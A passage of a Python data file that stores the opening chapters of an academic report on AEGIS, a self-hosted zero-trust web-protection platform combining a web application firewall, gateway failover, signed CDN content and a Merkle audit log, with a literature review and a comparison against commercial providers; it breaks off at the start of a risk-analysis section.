# -*- coding: utf-8 -*-
"""AEGIS body chapters + appendices as structured blocks, in the approved format.
Block kinds: CH(chapter), S(section), P(paragraph), LIST(bullets),
FIG(image placeholder), TBL(table), CODE(monospace)."""

BODY = [
# ===================== CHAPTER 1 =====================
("CH", 1, "Introduction"),

("S", "1.1 Background of the Project"),
("P", "Web applications and the application programming interfaces behind them are now the primary way organisations deliver services, and they are also the primary target of attackers. Two very different kinds of failure threaten them. The first is the application-layer attack: injection of malicious input, cross-site scripting, path traversal, command injection, and the automated probing that precedes them. The second is the availability failure: a single reverse proxy, firewall appliance, or content-delivery network that becomes a single point of failure, so that one outage, misconfiguration, or compromise takes the whole service down."),
("P", "A single content-delivery network (CDN) illustrates both problems at once. It is a single point of failure, because a global outage of that provider makes the protected site unreachable, and it is a single point of trust, because a compromised or misconfigured edge node can alter the content that reaches users without the origin being aware. Traditional defences treat these concerns separately: a web application firewall inspects requests, a load balancer spreads traffic, and a CDN caches content, but they are rarely combined into one verifiable system, and they often still assume that anything inside the perimeter can be trusted."),
("P", "The zero-trust model rejects that assumption. Instead of trusting a request because it has crossed a perimeter, a zero-trust system authenticates, authorises, and inspects every request on every hop. AEGIS was conceived to apply this principle to the full web-delivery path and, at the same time, to remove the single points of failure that cause outages. It combines a high-availability cluster of gateways, a web application firewall with automatic virtual patching, a signed multi-edge content-delivery network, and a tamper-evident audit log into one multi-tenant platform that an administrator manages from a single live console."),
("P", "Problem statement. The core problem this project addresses is that the controls needed to protect a modern web application \u2014 request inspection, high availability, content integrity, auditable accountability, security automation and strong operator authentication \u2014 are today supplied by separate products that are each trusted implicitly and that each record evidence in stores the customer cannot independently verify. This fragmentation has three consequences. First, it leaves residual single points of failure and single points of trust between the products, such as an implicitly trusted CDN edge, that no individual product removes. Second, it makes accountability weak, because an organisation cannot prove after an incident that its own logs were not altered. Third, it places an integrated capability out of reach of academic and small-organisation settings on grounds of cost and operational complexity. No widely available, self-hostable platform unifies these controls for multiple tenants while making its own behaviour independently verifiable; that absence is the problem AEGIS sets out to solve."),
("P", "Aim and research questions. The aim of the project is therefore to demonstrate that these controls can be unified in one practical, self-hostable, multi-tenant platform without sacrificing verifiability. Three questions guide the work: whether zero-trust request inspection, high availability and signed content delivery can be combined so that the loss or compromise of any single component neither takes the service down nor allows tampered content to be served; whether every security decision can be recorded so that its integrity is independently checkable rather than merely asserted; and whether the resulting platform can be built entirely from mature open-source components so that it is reproducible on ordinary academic hardware. The objectives in Section 1.2 operationalise this aim, and Chapter 3 and the evaluation that follows answer these questions on a running system."),
("P", "The scale of these risks has grown with the centralisation of web infrastructure. A small number of content-delivery and security providers now sit in front of a large fraction of the public web, which concentrates both capability and risk: a single configuration error or outage at one provider can make thousands of otherwise unrelated sites unreachable at once, as several widely reported provider outages have demonstrated. At the same time, distributed denial-of-service attacks have grown in volume and sophistication, with commodity botnets assembled from compromised consumer devices \u2014 the Mirai botnet being the canonical example [36] \u2014 able to generate application-layer request floods that are difficult to distinguish from legitimate traffic. The combination of concentrated infrastructure and increasingly automated attack tooling is precisely what motivates a security platform that an organisation can host and control directly."),
("P", "Beyond resilience, organisations in regulated sectors are increasingly concerned with data sovereignty: the requirement that security telemetry and the evidence of security decisions remain under the organisation's own control rather than in a provider's opaque store. AEGIS responds to this concern directly by keeping all state, including its tamper-evident audit log, inside the deployment that the organisation operates. The expected contributions of the project are therefore fourfold: a unified, self-hostable architecture that combines controls normally sold as separate products; an independently verifiable audit mechanism built on a Merkle transparency log; a reproducible open-source implementation that runs on ordinary academic hardware; and an honest evaluation that distinguishes demonstrated capabilities from those that remain future work."),

("S", "1.2 Project Goal"),
("P", "The primary goal of this project is to design, implement, and evaluate AEGIS, a zero-trust, multi-CDN security platform that protects web applications against application-layer attacks while remaining available when a single component is lost, and that produces verifiable evidence of every security decision it makes."),
("P", "The supporting objectives of the project are:"),
("LIST", [
 "Zero-trust request inspection: inspect every request with a web application firewall that detects SQL injection, cross-site scripting, path traversal and command injection, classifies each detection by severity, and maps it to the corresponding MITRE ATT&CK technique.",
 "High availability: distribute traffic across a cluster of three gateways with leader election, health checking, and automatic failover, removing the single point of failure.",
 "Signed content delivery: sign every asset at the origin with Ed25519 and verify its digest, signature and freshness at the gateway before an edge is allowed to serve it.",
 "Tamper-evident auditing: append every security event and administrative action to a Merkle transparency log whose signed tree head makes any later change detectable.",
 "Automatic virtual patching: scan registered applications, prove findings with real payloads, and install positive-security virtual patches on every gateway.",
 "Multi-tenancy: isolate each organisation's networks, assets, applications, users and policy from every other tenant.",
 "Operations and mobile response: provide a security-operations agent and an Android responder application that issues cryptographically signed response commands.",
 "Verifiability: provide a live verification tool and a red-team demonstration that exercise the platform end to end on a running deployment.",
]),

("S", "1.3 Project Scope"),
("P", "The scope of this project covers the full lifecycle of a zero-trust web-protection platform: receiving traffic at a load balancer, distributing it across a gateway cluster, inspecting every request in a web application firewall, routing clean traffic to protected applications, serving static content through a signed multi-edge CDN, recording every decision in a tamper-evident log, and managing all of this through a multi-tenant web console and a companion mobile application. Classification at the request level is a binary allow-or-block decision with a severity and a mapped attack technique, and at the application level a security posture score is derived from open findings."),
("P", "The following are out of scope for the implemented system: network-layer volumetric distributed denial-of-service mitigation, which is assumed to be handled upstream; a commercial global CDN footprint, since the content-delivery network is demonstrated with a local origin and two edges; and automated offensive action against third-party hosts, as the scanner only targets applications that a tenant has registered in its own inventory. These boundaries keep the project focused on verifiable zero-trust protection rather than on infrastructure that cannot be demonstrated in an academic setting."),
("P", "Stating these limitations precisely is itself part of the project's honesty requirement. The platform does not make a system impossible to attack or impossible to take offline: a sufficiently large volumetric flood that saturates upstream bandwidth will still deny service regardless of any software running on the host, and encryption of the delivery path protects content integrity and confidentiality in transit but does not by itself eliminate every privacy or operational risk. What AEGIS does guarantee is narrower and demonstrable: that no single component it owns is a single point of failure or of trust, that tampered or unverifiable content is refused, and that the record of its own decisions cannot be silently altered. The residual risks that remain outside these guarantees are identified in the risk analysis of Section 2.7 and revisited in the comparative evaluation of Section 5.4."),

("S", "1.4 Software Specification"),
("P", "AEGIS is implemented primarily in Python 3. The backend of every service is built on the FastAPI asynchronous web framework served by Uvicorn, with an asynchronous SQLAlchemy data-access layer over SQLite for local operation and PostgreSQL for the containerised deployment. The administrative console is a single-page application written in React with the Vite build tool and the Tailwind CSS framework, pre-compiled and served by the gateways."),
("P", "Traffic distribution uses HAProxy as the external load balancer, with a built-in Python failover balancer as a fallback when HAProxy is not installed. Cryptographic operations use Ed25519 signatures for content and transparency-log signing and SHA-256 digests for integrity, provided by the standard cryptographic libraries. The container stack is defined with Docker and Docker Compose, optional monitoring uses Prometheus and Grafana, and optional public exposure uses the Caddy web server for automatic HTTPS. The companion mobile application, AEGIS Responder, is built with Capacitor and packaged as an Android APK. Host-level enforcement, where enabled, uses the Linux nftables firewall. Development and testing were carried out on a Linux host."),

("S", "1.5 Hardware Configuration"),
("P", "Development and testing used a standard laptop-class machine with a multi-core x86-64 processor, 8 to 16 GB of RAM, and solid-state storage, which is sufficient to run the load balancer, the three gateway nodes, the origin, the two edges, the monitor, and a vulnerable demonstration application concurrently as separate processes or containers. Unlike a deep-learning project, AEGIS does not require a graphics processing unit; its workload is network and input-output bound rather than compute bound."),
("P", "For the high-availability demonstration the three gateways run as independent processes or containers so that one can be stopped to trigger a real failover. The companion AEGIS Responder application was tested on an Android device that pairs with the console over the local network. No specialised hardware is required, which keeps the platform reproducible on ordinary academic equipment."),

("S", "1.6 Software Description"),
("P", "The codebase is organised into clearly separated service packages under a single aegis namespace. The platform package implements the gateway: the request pipeline, the web application firewall, the vulnerability scanner, the security-operations agent, the multi-tenant API, and authentication. The origin package signs and serves authoritative content, while the edge package represents CDN edges that cache and serve that content. The cdn and core packages hold the shared zero-trust verification and cryptographic primitives, and the monitor package provides the Byzantine-fault-tolerant health monitor used by the cluster."),
("P", "The db package defines the SQLAlchemy models and the shared database used by all gateways for state synchronisation. The web package contains the pre-built React console that every gateway serves, and the labapp package is an intentionally vulnerable demonstration application used as a scan and attack target. A command-line runner starts the whole topology locally without Docker, and a verification tool and red-team demonstration script exercise the running system. The mobile application is kept in a separate package and communicates only through the gateway's mobile API."),

("S", "1.7 Network Requirements"),
("P", "AEGIS is a networked platform. The HAProxy load balancer listens on the public port and forwards to the gateway nodes, each of which listens on its own port. The origin and the two edges listen on separate ports, and the health monitor on another, so that the entire topology can run on a single host for demonstration or be distributed across hosts in a real deployment. The gateways share a single database for policy and state, which is how a virtual patch or an IP block created on one gateway takes effect on all of them."),
("P", "For protected traffic, clients reach applications through the load balancer and the active gateway using ordinary HTTP or, when the Caddy profile is enabled, HTTPS with automatically issued certificates. The platform can also discover hosts on the local network for the asset inventory. The AEGIS Responder mobile application requires network connectivity to the gateway only during pairing and when issuing a response command; the signing key it uses never leaves the device."),

("S", "1.8 Security Considerations"),
("P", "Because AEGIS is itself a security product, its own posture was a design concern. All content and audit signing uses Ed25519 keys held by the origin and the leader gateway, and the transparency log's signed tree head allows any party to detect tampering. Access to the console is governed by role-based access control, so that analyst, organisation-administrator, and super-administrator roles see and do only what their role permits, and every administrative action is written to the tamper-evident audit log."),
("P", "Multi-tenancy enforces strict isolation: a user bound to one organisation cannot read or affect another organisation's data, and the vulnerability scanner refuses any target that is not registered in the requesting tenant's own inventory. The mobile responder generates a non-exportable key inside the device and signs every command, so a stolen pairing code alone cannot issue actions. Secrets such as the database password and signing keys are generated locally and are never embedded in the source code, and sensitive values are kept out of logs and reports."),

# ===================== CHAPTER 2 =====================
("CH", 2, "System Methodology and Analysis"),

("S", "2.1 Methodology"),
("P", "The project followed an iterative and incremental methodology. Rather than attempting to build the entire platform in a single pass, each capability was developed as a vertical slice that could be run and tested on its own before being integrated: first the multi-tenant data model and authentication, then the gateway cluster and failover, then the web application firewall and the vulnerable demonstration target, then the scanner with automatic virtual patching, then the signed content-delivery network and the transparency log, and finally the security-operations agent and the mobile responder."),
("P", "Each iteration ended with verification on a running system rather than on paper. A dedicated verification tool was written early and extended throughout the project so that every new capability could be exercised automatically, and a red-team demonstration script was used to confirm that real attacks are blocked. This verification-driven approach kept the claims in this report grounded in observed behaviour and made regressions visible as soon as they were introduced."),

("S", "2.2 Literature Review"),
("P", "This section reviews the body of standards, research and practice on which AEGIS builds. The literature is organised by the themes that correspond to the platform's capabilities \u2014 zero-trust architecture, web application firewalls, content-delivery integrity, tamper-evident logging, high availability, security automation, passwordless authentication, and cloud-native operations \u2014 and the section closes by identifying the gap that this project addresses. The purpose of the review is twofold: to ground each design decision in established knowledge, and to show that the combination of capabilities AEGIS unifies has not previously been available in a single self-hostable platform."),

("S", "2.2.1 Zero-Trust Security Architecture"),
("P", "The zero-trust model abandons the traditional assumption that a network perimeter separates a trusted interior from a hostile exterior. In its place it requires that every request be authenticated, authorised and inspected on its own merits, regardless of where it originates. The model is defined authoritatively by the United States National Institute of Standards and Technology in Special Publication 800-207 [1], which sets out its tenets: resources are protected individually, access is granted per-session with least privilege, and trust is never implicit but continually evaluated. These tenets echo the classical security principles articulated by Saltzer and Schroeder [2], in particular least privilege, fail-safe defaults and complete mediation, which remain the foundation of secure system design. AEGIS adopts this posture directly: every request that reaches a gateway is treated as untrusted and is mediated by the firewall before it can reach a protected application, and even content retrieved from the platform's own delivery edges is verified rather than trusted."),

("S", "2.2.2 Web Application Firewalls and the OWASP Top 10"),
("P", "Web application firewalls (WAFs) inspect application-layer traffic to detect and block attacks such as injection, cross-site scripting and path traversal. The canonical catalogue of the risks they address is the OWASP Top 10 [3], which has shaped both industry practice and the rule sets of open-source firewalls such as the OWASP ModSecurity Core Rule Set [4]. Comparative studies of WAF solutions by Razzaq et al. [5] and Prandl et al. [6] observe that signature-based firewalls are effective against known attack classes but can be bypassed by novel or obfuscated payloads and can generate false positives that erode operator trust. The same studies note that a firewall is only one control and does not by itself provide availability or content integrity. These findings informed two decisions in AEGIS: detections are mapped to the MITRE ATT&CK framework [7] and ranked by severity so that operators can reason about them, and the firewall is paired with a scanner that proves findings with real payloads and installs positive-security virtual patches, reducing reliance on signatures alone."),

("S", "2.2.3 Content-Delivery Networks and Content Integrity"),
("P", "Content-delivery networks (CDNs) replicate content across geographically distributed edge servers to improve availability and latency, an architecture described in detail for a large commercial network by Nygren et al. [8]. Conventional CDNs, however, require the customer to trust each edge implicitly: a compromised or misconfigured edge can serve altered content without detection. The web platform's response to this risk is Subresource Integrity (SRI) [9], a W3C recommendation that lets a page declare the cryptographic digest of a resource so that a browser can reject a tampered copy. AEGIS generalises this idea on the server side: the origin signs every asset with an Ed25519 key [10], and the gateway verifies the digest, the signature and the freshness of the content before any edge is permitted to serve it, so that integrity does not depend on trusting the edge."),

("S", "2.2.4 Tamper-Evident Logging and Certificate Transparency"),
("P", "Accountability in a security system depends on logs that cannot be silently altered after the fact. The foundational construction is the Merkle hash tree [11], in which each internal node commits to the hashes of its children so that any change to a leaf changes the root. Crosby and Wallach [12] showed how to build efficient tamper-evident logs on this structure, and the technique was deployed at Internet scale in Certificate Transparency, standardised as RFC 6962 [13], to make the issuance of TLS certificates publicly auditable. AEGIS applies the same principle internally: every event and action is appended to a Merkle transparency log whose tree head is signed by the elected leader using Ed25519 [10] over SHA-256 hashes [14], so that any attempt to modify, reorder or delete history is detectable by recomputing the root. This gives the platform an audit trail whose integrity an auditor can verify independently rather than having to trust the operator."),

("S", "2.2.5 High Availability and Distributed Consensus"),
("P", "A protection system that is itself a single point of failure is of limited value, so high availability is a first-class concern. Fault-tolerant services commonly replicate state across several nodes and elect a leader to coordinate singleton duties; the understandable consensus algorithm Raft, introduced by Ongaro and Ousterhout [15], popularised a term-based leader election with health-based failover that is now widely used. AEGIS follows this pattern in a lightweight form suited to its scale: three identical gateways share one database and elect a leader by term, health checks detect the loss of the active gateway, and traffic moves to a healthy standby while a new leader is promoted, all without manual intervention. The design goal, consistent with the fail-safe-defaults principle [2], is that losing a gateway reduces capacity but never removes protection."),

("S", "2.2.6 Security Orchestration, Automation and Response"),
("P", "As the volume of security telemetry has grown, the discipline of Security Orchestration, Automation and Response (SOAR) has emerged to codify repeatable responses to common events, reducing the time between detection and action; the category was defined and surveyed by Gartner [16]. SOAR systems typically express responses as playbooks that watch for a condition and then take a bounded, auditable action. AEGIS incorporates this idea through a security-operations agent that evaluates events against configurable playbooks and proposes or takes permission-scoped actions, such as blocking an abusive source, with every action recorded in the transparency log so that automation never undermines accountability."),

("S", "2.2.7 Passwordless Authentication with FIDO2 and WebAuthn"),
("P", "Passwords remain the weakest link in many systems, being susceptible to phishing, reuse and theft. The FIDO2 project and its W3C component, the Web Authentication (WebAuthn) specification [17], address this by replacing shared secrets with public-key credentials bound to an authenticator and to the relying party's origin, so that there is no secret to phish or to steal from the server [18]. AEGIS implements WebAuthn so that operators can register platform-bound passkeys and authenticate without a password, raising the assurance of console access while retaining a conventional credential as a fallback. This directly strengthens the human-facing attack surface that firewalls and transparency logs cannot protect."),

("S", "2.2.8 Cloud-Native Deployment, Observability and Compliance"),
("P", "Modern security platforms are increasingly deployed as cloud-native workloads orchestrated by Kubernetes, whose design lineage is described by Burns et al. [19], and packaged for repeatable installation with tools such as Helm [20]. Operating such systems reliably depends on observability: Prometheus established a widely used model for metric collection and alerting [21], while distributed tracing, pioneered conceptually by Google's Dapper [22] and standardised by the vendor-neutral OpenTelemetry project [23], makes the path of a request across services visible. Alongside operational visibility, organisations must demonstrate conformance to recognised control frameworks; the NIST Cybersecurity Framework 2.0 [24] and the OWASP Application Security Verification Standard [25] are two of the most widely adopted. AEGIS embraces all four concerns: it ships Kubernetes manifests and a Helm chart, exposes Prometheus metrics and an optional OpenTelemetry tracing path, and presents a live compliance dashboard that maps the platform's real state to the NIST and OWASP frameworks rather than to a static checklist."),

("S", "2.2.9 Distributed Denial-of-Service Attacks and Mitigation"),
("P", "Distributed denial-of-service (DDoS) attacks seek to exhaust a target's resources from many sources at once, and are conventionally grouped by the network layer they target. Volumetric attacks at layers 3 and 4 saturate bandwidth or connection state with floods such as SYN or UDP floods, whereas application-layer (layer 7) attacks issue seemingly valid HTTP requests that are expensive to serve and hard to separate from genuine users. The analysis of the Mirai botnet by Antonakakis et al. [36] showed that attack volumes assembled from compromised consumer devices can exceed the capacity of individual targets, which is why mitigation is increasingly distributed and placed close to the network edge, a prevalence the European Union Agency for Cybersecurity continues to document in its threat-landscape reporting [35]. A practical software defence combines per-source rate limiting, sliding-window flood detection and automatic, time-bounded blocking; the literature is equally clear, however, that software mitigation cannot defeat an attack that saturates upstream bandwidth \u2014 a limitation AEGIS states explicitly rather than claiming to overcome."),
("S", "2.2.10 Bot Management and Automation Detection"),
("P", "A large and growing share of web traffic originates from automated clients rather than humans. Some, such as search-engine crawlers, are benign; others perform credential stuffing, content scraping, inventory hoarding or vulnerability probing. Distinguishing automated from human traffic \u2014 bot management \u2014 draws on signals such as request cadence, the shape and ordering of HTTP headers, the absence of browser-like behaviour, and the reputation of the source address. Because any single signal is easily forged, modern approaches combine several into a behavioural score and apply graduated responses rather than a binary block, in keeping with the defence-in-depth philosophy that underlies the OWASP guidance on automated threats [3]. This informs the reputation and anomaly subsystems of AEGIS, which score a source rather than relying on any one indicator."),
("S", "2.2.11 Machine Learning for Anomaly Detection"),
("P", "Rule-based detection reliably catches known attack patterns but struggles with novel or low-and-slow behaviour. Unsupervised anomaly detection complements it by learning the shape of normal traffic and flagging outliers without labelled attack data. The Isolation Forest algorithm of Liu, Ting and Zhou [34] is widely used for this purpose because it isolates anomalies efficiently in high-dimensional feature spaces and scales to large volumes. In a security context, features such as request rate, the diversity of attack techniques from a source, the number of distinct paths probed and the proportion of blocked requests can be assembled into a per-source feature vector and scored for how far it departs from the population. The literature stresses two cautions that AEGIS adopts directly: such models must be advisory and must not take destructive action autonomously, and their output must be explainable so that an analyst can understand why a source was flagged."),
("S", "2.2.12 API Security: Authentication, Tokens and Rate Limiting"),
("P", "As functionality has moved behind application programming interfaces, whose architectural foundations were set out by Fielding [26], the security of those interfaces has become a discipline in its own right, codified in the OWASP API Security Top 10 [37]. Two authentication models dominate. Stateful sessions identify a user through an opaque cookie backed by server-side state, whereas stateless tokens such as the JSON Web Token (JWT) defined in RFC 7519 [38] carry signed claims that a server can verify without a shared session store, which suits distributed and machine-to-machine access; delegated authorisation between services is standardised by the OAuth 2.0 framework [39]. Alongside authentication, APIs require per-client rate limiting, schema validation and scoped credentials, so that a leaked key grants only the narrow access for which it was issued. These principles inform the authenticated console API of AEGIS and its design for scoped machine access."),
("S", "2.2.13 Deception Technology and Honeypots"),
("P", "Deception shifts part of the defender's effort from detecting attacks to luring them into revealing themselves. A honeypot is a resource with no legitimate purpose, so that any interaction with it is by construction suspicious; Spitzner's foundational treatment [40] distinguishes low-interaction decoys, which merely record contact, from high-interaction systems that engage an attacker in order to study their behaviour. Applied to web traffic, decoy paths that no genuine client would ever request \u2014 exposed secret files, version-control directories, administrative panels and known web-shell locations \u2014 act as high-confidence tripwires: a request for one is near-certain reconnaissance. Because the false-positive rate is extremely low, a honeypot hit is a sound basis for an automatic, if time-bounded, protective response. AEGIS uses precisely this principle in its active-defence layer."),
("S", "2.2.14 Security Alerting, Incident Response and SIEM Integration"),
("P", "Detection is only useful if it reaches a responder and is placed in a wider picture. The NIST Computer Security Incident Handling Guide [33] frames incident response as a lifecycle of preparation, detection and analysis, containment, eradication and recovery, and post-incident learning, in which timely alerting is essential. Operationally this is supported by two complementary mechanisms: real-time notification to channels such as e-mail, chat webhooks or paging systems, and forwarding of structured events to a Security Information and Event Management (SIEM) platform for correlation across sources. Mapping each detection to a shared taxonomy such as MITRE ATT&CK [7] lets disparate events be correlated and reasoned about consistently. AEGIS adopts this model: it classifies events by ATT&CK technique and provides both outbound alerting and structured export paths for external correlation."),
("S", "2.2.15 Security Response Headers and Content Security Policy"),
("P", "A defence that inspects incoming requests is only half of application security; the response a browser receives must itself constrain what a page is permitted to do. A set of HTTP response headers, catalogued and kept current by the OWASP Secure Headers Project [42], instructs the browser to enforce transport security, to refuse framing, to withhold referrer information and to suppress content-type sniffing. The most expressive of these is the Content Security Policy (CSP) standardised by the W3C [43], which declares the exact origins from which scripts, styles and other resources may load and so provides a strong second line of defence against cross-site scripting even when an injection flaw exists in the application. The literature notes that a policy is most effective when it avoids broad allowances such as \u2018unsafe-inline\u2019 and instead authorises individual inline scripts with a per-response nonce. AEGIS applies exactly this model at the gateway, rewriting inline markup with a fresh nonce and attaching a hardened header set to every proxied response, so that protection does not depend on each origin application being configured correctly."),
("S", "2.2.16 Policy-as-Code and Detection-as-Code"),
("P", "As detection logic has grown, the community has moved from configuring rules through graphical consoles to expressing them as versioned, reviewable text \u2014 the practices known as policy-as-code and detection-as-code. The Open Policy Agent project [44], now a graduated project of the Cloud Native Computing Foundation, popularised the evaluation of declarative policies as a general-purpose decision layer for authorisation and admission control, while the Sigma format [45] provides a vendor-neutral way to write detection rules once and compile them for many back-ends. The shared benefits are that rules live in source control, pass through code review, and can be tested before deployment, so that a change in security posture is auditable rather than silent. AEGIS adopts this philosophy with a small, declarative rule engine whose rules match on request attributes and emit a graduated action; a candidate rule set is validated and can be dry-run against sample requests before it is ever enforced, mirroring the test-before-deploy discipline the literature recommends."),
("S", "2.2.17 Verifiable Backup and Disaster Recovery"),
("P", "Resilience is incomplete without the ability to recover known-good configuration after corruption, misconfiguration or compromise. The NIST Contingency Planning Guide [46] frames backup and recovery as a core control, and stresses that a backup is only trustworthy if its integrity can be confirmed before it is restored \u2014 an untrusted or tampered backup is itself an attack vector. A standard way to provide that assurance is a keyed hash: the Hash-based Message Authentication Code defined in RFC 2104 [47] lets the platform seal exported state so that any later modification is detected and a forged backup cannot be substituted without the secret key. AEGIS follows this guidance by exporting its security-relevant configuration inside an HMAC-sealed envelope and verifying that seal before any restore is applied, so that disaster recovery cannot itself become a means of silently altering the platform's policy."),
("S", "2.2.18 Machine Learning and Large Language Models for Web Defence"),
("P", "Two strands of artificial-intelligence research bear directly on application security. The older strand applies machine learning to attack detection: Kruegel and Vigna showed that statistical models of normal request parameters can flag web-based attacks that evade fixed signatures [50], and supervised classifiers over lexical features of a request remain an effective complement to rule-based firewalls, particularly against obfuscated payloads, provided they are trained on a representative corpus and evaluated on held-out data using libraries such as scikit-learn [49]. The newer strand concerns the large language models now embedded in applications and in security operations themselves. Placing a model behind a web endpoint introduces prompt injection, which the OWASP Top 10 for Large Language Model Applications ranks as the foremost risk of that class [48]; the same technology, used defensively, can summarise incidents and draft detection logic for a human analyst. The literature is consistent on one point: these models are probabilistic and can err, so their output must be bounded by deterministic validation and human approval rather than trusted outright. AEGIS reflects both strands \u2014 a supervised firewall classifier and a prompt-injection shield on the detection side, and model-assisted incident triage and rule drafting on the response side \u2014 while keeping every language-model output advisory, grounded in real data, and subject to a deterministic fallback."),
("S", "2.2.19 Synthesis and Research Gap"),
("P", "Taken together, the literature shows that each capability AEGIS provides is well founded individually: zero-trust architecture [1], application-layer inspection against the OWASP risks [3], signed content delivery [9][10], Merkle-based tamper-evident logging [11][13], consensus-style high availability [15], security automation [16], passwordless authentication [17], and cloud-native operation with observability and compliance mapping [19][21][23][24]. What the literature does not describe is a single, self-hostable platform that unifies these capabilities for multiple tenants. Commercial offerings address them in isolation \u2014 a WAF here, a CDN there, a separate logging or SOAR product \u2014 each trusted implicitly and each recording evidence in provider-controlled stores that the customer cannot independently verify. This fragmentation, and its cost and opacity for academic and small-organisation settings, is the gap that AEGIS addresses. The remainder of this chapter examines the existing systems in more detail and derives the requirements and design that follow from this gap."),

("S", "2.3 Existing Systems and Commercial Solutions"),
("P", "Existing approaches to web protection typically separate the concerns that AEGIS unifies. A standalone web application firewall, whether an appliance or a cloud service such as those benchmarked in the comparative studies cited above [5][6], inspects requests but does not provide high availability of the delivery path or content-integrity guarantees. A commercial content-delivery network improves availability and latency [8] but is itself a single provider whose edges are trusted implicitly; if an edge is compromised or misconfigured, altered content can be served without detection. A load balancer removes a single point of failure for a pool of servers but performs no security inspection. Dedicated logging and SOAR products add analysis and automation but as further separate systems to integrate and fund."),
("P", "These tools are also usually opaque. They record events in provider-controlled logs that the customer cannot independently verify, and they rarely map detections to a common framework or expose the exact signature that fired. In academic and small-organisation settings they are frequently out of reach because of cost and operational complexity. The gap that AEGIS addresses, as established in the literature review, is the absence of a single, self-hostable system that combines zero-trust inspection, high availability, signed delivery, independently verifiable auditing, security automation and passwordless operator access in one multi-tenant platform."),
("P", "To position AEGIS precisely it is useful to compare it with the commercial and open-source systems that address parts of the same problem. The comparison is made on capability and architecture, not on raw scale: a single-machine academic prototype cannot and does not claim to match the global capacity of a commercial provider. What the comparison shows is where AEGIS unifies, and makes independently verifiable, capabilities that are elsewhere separate or opaque."),
("P", "Cloudflare is the most prominent integrated provider, offering a CDN, DDoS mitigation, a managed web application firewall, authoritative DNS, TLS termination, bot management and a zero-trust access product from a single global network. Its strengths are enormous edge capacity and operational maturity. Its limitations, from the perspective of this project, are that it is a single external provider that terminates TLS and is therefore implicitly trusted with plaintext, that its logs and analytics live in its own platform rather than in a store the customer can independently verify, and that its model assumes the customer is willing to route traffic through third-party infrastructure \u2014 an assumption that conflicts with strict data-sovereignty requirements."),
("P", "Akamai and Fastly are comparable edge platforms: Akamai is known for the scale of its distributed network and its enterprise security services, while Fastly emphasises a programmable edge with rapid cache invalidation. Amazon CloudFront integrates tightly with the AWS ecosystem and its AWS WAF and Shield services. For the purposes of this comparison all three share the architectural characteristics of Cloudflare: they are powerful, globally distributed and operationally mature, but they are external providers whose edges are trusted implicitly and whose evidence is held in provider-controlled stores."),
("P", "At the dedicated-firewall end, Imperva offers a mature enterprise web application firewall and DDoS protection, available both as a cloud service and as an appliance. In the open-source world, the combination of the ModSecurity engine with the OWASP Core Rule Set [3] provides transparent, self-hostable request inspection and is a direct influence on AEGIS; but it is only a firewall, providing neither high availability of the delivery path, nor signed content integrity, nor tamper-evident auditing, nor a multi-tenant console. Network-level tools such as Suricata and CrowdSec, and host-level tools such as Fail2ban, address adjacent concerns but must each be integrated and operated separately. Table 2.1 summarises the comparison."),
("TBL", ["Capability", "Cloudflare (commercial)", "ModSecurity + CRS (OSS)", "AEGIS (this project)"], [
 ["Application-layer WAF inspection", "Yes (managed rules)", "Yes (Core Rule Set)", "Yes, with automatic virtual patching"],
 ["Volumetric L3/L4 DDoS absorption", "Yes (global network)", "No", "Partial (L7 rate/flood only; no upstream absorption)"],
 ["High-availability delivery path", "Yes", "No", "Yes (three-gateway leader election and failover)"],
 ["Signed content integrity at the edge", "No (edge trusted implicitly)", "No", "Yes (Ed25519 signing and gateway verification)"],
 ["Independently verifiable audit log", "No (provider-controlled store)", "No", "Yes (Merkle transparency log with signed head)"],
 ["Multi-tenant management console", "Yes", "No", "Yes"],
 ["Self-hostable / data sovereignty", "No", "Yes", "Yes"],
 ["Passwordless operator access", "Yes (Access product)", "No", "Yes (FIDO2 / WebAuthn passkeys)"],
 ["Licensing cost model", "Subscription", "Free and open-source", "Free and open-source"],
], "Table 2.1: Capability and architecture comparison of AEGIS with a representative commercial provider and the leading open-source WAF stack. Scale and capacity are deliberately excluded; the comparison concerns integration and verifiability."),
("P", "The comparison clarifies the contribution of AEGIS. It does not compete with commercial providers on raw capacity, and it is explicit that it cannot absorb a volumetric attack that saturates upstream bandwidth. What it offers instead is a combination that none of the compared systems provides at once: integrated inspection, high-availability delivery, cryptographically signed content integrity and an independently verifiable audit trail, in a single multi-tenant platform that an organisation can host on its own hardware at no licensing cost. This is the research gap identified in the literature review, expressed as a concrete set of design choices that the remainder of the report realises and evaluates."),

("S", "2.4 Proposed System"),
("P", "The proposed system, AEGIS, is a single multi-tenant platform that an organisation can self-host to protect its web applications end to end. Every request enters through a load balancer and is handled by one of three cooperating gateways. On the active gateway the request passes through the web application firewall, which either blocks it, recording a classified and attack-mapped event, or forwards it to the protected application. Static content is delivered through a zero-trust CDN in which the origin signs each asset and the gateway verifies it before an edge serves it."),
("P", "Behind the data path, the platform maintains a shared database so that all gateways enforce the same policy, a vulnerability scanner that discovers weaknesses and installs virtual patches automatically, a tamper-evident transparency log that records every event and action, a security-operations agent that assists the analyst, and a mobile responder for action on the move. The result is a system in which protection, availability, integrity, and accountability are properties of one platform rather than of four disconnected products."),

("S", "2.5 Requirement Analysis"),
("P", "The functional requirements of AEGIS are that it shall inspect and block malicious requests in real time; distribute traffic across a gateway cluster and continue serving when a gateway fails; sign content at the origin and verify it before delivery; scan registered applications and apply virtual patches; record every event and action in a tamper-evident log; isolate tenants from one another; authenticate users and enforce role-based access control; present all of this in a live console; and allow signed response actions from a mobile device."),
("P", "The non-functional requirements are security, availability, integrity, performance, usability, and verifiability. The platform must fail safe, so that the loss of a gateway degrades capacity but not protection; it must keep per-request overhead low enough for interactive use; it must present information clearly to operators of differing expertise; and, above all, it must make its own behaviour independently checkable. These requirements shaped the architecture described in Section 2.8 and the implementation described in Chapter 3."),

("S", "2.6 Feasibility Study"),
("P", "Technically, the project is feasible because it is built entirely on mature, well-documented open-source components: FastAPI and SQLAlchemy for the services, HAProxy for load balancing, React for the console, standard Ed25519 and SHA-256 primitives for cryptography, and Docker for packaging. No experimental or unavailable technology is required, and the whole topology runs on a single ordinary machine."),
("P", "Operationally, the platform is feasible because it is designed to be self-hosted and managed from one console, with a command-line runner for local use and a container stack for deployment. Economically, it is feasible because every component is free and open-source, so the only real costs are the host that runs it and the time to operate it. Legally and ethically, it is feasible because the scanner acts only on a tenant's own registered applications and the red-team demonstration attacks only the platform's own vulnerable test application, keeping all offensive activity within authorised boundaries. On all four dimensions the project is feasible."),

("S", "2.7 Risk Analysis"),
